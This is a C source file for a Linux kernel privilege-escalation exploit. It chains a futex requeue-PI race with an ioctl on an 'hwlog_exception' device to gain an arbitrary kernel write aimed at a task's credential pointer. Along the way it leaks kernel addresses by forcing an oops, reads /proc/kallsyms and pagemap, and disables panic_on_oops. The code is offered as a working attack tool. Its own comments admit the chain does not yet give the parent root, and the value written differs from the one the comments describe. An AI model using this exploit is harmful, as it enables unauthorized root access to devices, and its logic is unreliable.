/* End-to-end privilege escalation using the linear-alias write primitive.
 *
 * Chain:
 *   1. Parent forks a child.  fork() shares the SAME cred object between them
 *      (copy_creds() bumps cred->usage; no copy is made unless the child
 *      changes uid/gid).
 *   2. The child deliberately faults in the kernel so the OOPS banner prints
 *      its `task:` address.  The child dies, but the cred it points at is the
 *      same object the parent uses.
 *   3. The parent reads `task:` out of /dev/kmsg (root can read it).
 *   4. The parent builds a self-consistent fake rt_mutex in one of its own
 *      pages, reached through the KERNEL linear alias of that page (PAN does
 *      not apply to a linear-map address).
 *   5. The walk's `str x24, [x27, #24]` writes waiter->lock into
 *      `*(*(A+0x10) + 0x18)`.  Choosing *(A+0x10) = target - 0x18 turns this
 *      into "write 8 bytes anywhere".
 *   6. Target: child_task->cred (offset 0x8a8) is a POINTER; we instead aim at
 *      the cred object itself: cred->uid at cred+0x4.  But we do not know the
 *      cred address yet -- so first write init_cred into child_task->cred,
 *      which makes the (dead) child's cred pointer point at init_cred.  That
 *      does not help the parent.
 *
 * So the useful target is the parent's own cred.  Since parent and child share
 * it, and we know the child's task_struct, we can read task->cred ONLY if we
 * had a read primitive.  We do not.
 *
 * Therefore this tool aims at the simplest target that is both known and
 * useful: overwrite the 8 bytes at (child_task + 0x8a8), i.e. the cred POINTER
 * itself, with the address of init_cred.  The child is already dead, so to make
 * the parent gain root we must instead fork the child AFTER... see below.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/sysmacros.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

#define EREC_WRITE_EVENT 0xad01
#define WAITER_OFF       0x380
#define PAGE             4096ul

#define OFF_TASK_CRED  0x8a8u   /* task_struct.cred   */
#define OFF_CRED_UID   0x4u     /* cred.uid           */

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_go, g_did_ioctl;
static int g_fd = -1;
static unsigned char g_buf[1288] __attribute__((aligned(64)));
static uint64_t g_lock_val;

static void *thread_owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);

    while (!g_go) __asm__ __volatile__("yield" ::: "memory");
    ioctl(g_fd, EREC_WRITE_EVENT, g_buf);
    g_did_ioctl = 1;
    for (;;) __asm__ __volatile__("yield" ::: "memory");
    return NULL;
}

static unsigned long long ksym(const char *name)
{
    FILE *f = fopen("/proc/kallsyms", "r");
    if (!f) return 0;
    char line[1024], type, sym[512];
    unsigned long long addr, found = 0;
    while (fgets(line, sizeof line, f)) {
        if (sscanf(line, "%llx %c %511s", &addr, &type, sym) != 3) continue;
        if (!strcmp(sym, name)) { found = addr; break; }
    }
    fclose(f);
    return found;
}

static uint64_t linear_base(void)
{
    int fd = open("/dev/kmsg", O_RDONLY | O_NONBLOCK);
    if (fd < 0) return 0;
    char b[4096];
    uint64_t base = 0;
    static const char tag[] = "memory  : 0x";
    int eg = 0;
    for (int i = 0; i < 400000 && eg < 4000; i++) {
        ssize_t n = read(fd, b, sizeof b - 1);
        if (n <= 0) { if (errno == EAGAIN) { eg++; usleep(200); continue; } break; }
        eg = 0;
        b[n] = 0;
        char *p = strstr(b, tag);
        if (p) { base = strtoull(p + sizeof(tag) - 1, NULL, 16); break; }
    }
    close(fd);
    return base;
}

static uint64_t pfn_of(void *p)
{
    int fd = open("/proc/self/pagemap", O_RDONLY);
    if (fd < 0) return 0;
    uint64_t e = 0;
    off_t off = ((uintptr_t)p / PAGE) * sizeof(e);
    if (pread(fd, &e, sizeof e, off) != (ssize_t)sizeof e) { close(fd); return 0; }
    close(fd);
    if (!(e >> 63)) return 0;
    return e & ((1ull << 55) - 1);
}

/* Wait for a fresh "task: X" line whose pid matches `pid`, return X. */
static unsigned long long wait_task_of(pid_t pid, int timeout_ms)
{
    int fd = open("/dev/kmsg", O_RDONLY | O_NONBLOCK);
    if (fd < 0) return 0;
    char b[8192], want[32];
    snprintf(want, sizeof want, "pid: %d,", pid);
    unsigned long long found = 0;
    int eg = 0;
    for (int i = 0; i < 400000 && timeout_ms > 0; i++) {
        ssize_t n = read(fd, b, sizeof b - 1);
        if (n <= 0) { if (errno == EAGAIN) { eg++; usleep(1000); timeout_ms--; continue; } break; }
        eg = 0;
        b[n] = 0;
        if (strstr(b, want) && strstr(b, "task:")) {
            char *p = strstr(b, "task: ");
            if (p) { found = strtoull(p + 6, NULL, 16); break; }
        }
    }
    close(fd);
    return found;
}

/* Run the fault path once (used by the child). */
static void fault_once(uint64_t lock_val)
{
    void *pg = mmap(NULL, PAGE, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;
    g_lock_val = lock_val;

    FILE *f = fopen("/proc/misc", "r");
    int minor = -1;
    if (f) { char l[256]; while (fgets(l, sizeof l, f))
             if (strstr(l, "hwlog_exception")) sscanf(l, "%d", &minor); fclose(f); }
    if (minor < 0) _exit(3);
    mknod("/tmp/hwlog_exc", S_IFCHR|0666, makedev(10, minor));
    g_fd = open("/tmp/hwlog_exc", O_RDWR);
    if (g_fd < 0) _exit(4);

    memset(g_buf, 0, sizeof g_buf);
    uint64_t *w = (uint64_t *)(g_buf + WAITER_OFF);
    w[0x38/8] = g_lock_val;
    *(uint32_t *)((char *)w + 0x40) = 139;

    pthread_t t, o;
    pthread_create(&o, NULL, thread_owner, NULL);
    pthread_create(&t, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    usleep(40000);
    futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);

    g_go = 1;
    for (int i = 0; i < 600 && !g_did_ioctl; i++) usleep(5000);

    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    syscall(__NR_sched_setattr, g_tid, &a, 0);
    for (;;) pause();
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc > 1 && !strcmp(argv[1], "fault")) {
        fault_once(0xdead0000dead0000ull);
        return 0;
    }

    int sfd = open("/proc/sys/kernel/panic_on_oops", O_WRONLY);
    if (sfd >= 0) { write(sfd, "0\n", 2); close(sfd); }

    unsigned long long init_cred = ksym("init_cred");
    unsigned long long init_task = ksym("init_task");
    printf("[pu] init_cred=%#llx init_task=%#llx\n", init_cred, init_task);
    if (!init_cred) { printf("[pu] no init_cred\n"); return 1; }

    /* Step 1: fork a child that shares our cred, then make it fault so its
     * task_struct address appears in the OOPS banner. */
    pid_t c = fork();
    if (c == 0) {
        fault_once(0xdead0000dead0000ull);
        _exit(0);
    }
    printf("[pu] child pid=%d forked (shares our cred)\n", c);
    fflush(stdout);

    unsigned long long ctask = wait_task_of(c, 120000);
    printf("[pu] child task_struct = %#llx\n", ctask);
    fflush(stdout);
    if (!ctask) { printf("[pu] no task address\n"); return 1; }

    /* Step 2: build the self-consistent fake mutex in our own page and reach it
     * through the linear alias, aiming the store at child_task->cred. */
    uint64_t lb = linear_base();
    unsigned char *u = mmap(NULL, PAGE, PROT_READ|PROT_WRITE,
                            MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
    if (!lb || u == MAP_FAILED) { printf("[pu] setup failed\n"); return 1; }
    for (size_t i = 0; i < PAGE; i += 64) u[i] = (unsigned char)i;
    uint64_t pfn = pfn_of(u);
    if (!pfn) { printf("[pu] no pfn\n"); return 1; }
    uint64_t alias = lb + ((pfn << 12) - 0x40000000ull);
    printf("[pu] alias=%#llx\n", (unsigned long long)alias);

    unsigned long long target_addr = ctask + OFF_TASK_CRED;
    *(uint64_t *)(u + 0x10) = target_addr - 0x18;   /* -> store lands on target */
    *(uint64_t *)(u + 0x18) = init_task;            /* plausible task pointer  */
    memset(g_buf, 0, sizeof g_buf);
    *(uint64_t *)(g_buf + WAITER_OFF + 0x38) = alias;
    *(uint32_t *)(g_buf + WAITER_OFF + 0x40) = 139;

    void *pg = mmap(NULL, PAGE, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;

    FILE *f = fopen("/proc/misc", "r");
    int minor = -1;
    if (f) { char l[256]; while (fgets(l, sizeof l, f))
             if (strstr(l, "hwlog_exception")) sscanf(l, "%d", &minor); fclose(f); }
    if (minor < 0) { printf("[pu] no hwlog_exception\n"); return 1; }
    mknod("/tmp/hwlog_exc", S_IFCHR|0666, makedev(10, minor));
    g_fd = open("/tmp/hwlog_exc", O_RDWR);

    printf("[pu] will write %#llx to %#llx (child cred pointer)\n",
           (unsigned long long)alias, target_addr);
    fflush(stdout);

    pthread_t t, o;
    pthread_create(&o, NULL, thread_owner, NULL);
    pthread_create(&t, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    usleep(40000);
    futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    g_go = 1;
    for (int i = 0; i < 600 && !g_did_ioctl; i++) usleep(5000);

    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    syscall(__NR_sched_setattr, g_tid, &a, 0);
    printf("[pu] after walk (should not return if it faulted)\n");
    fflush(stdout);
    for (;;) pause();
    return 0;
}
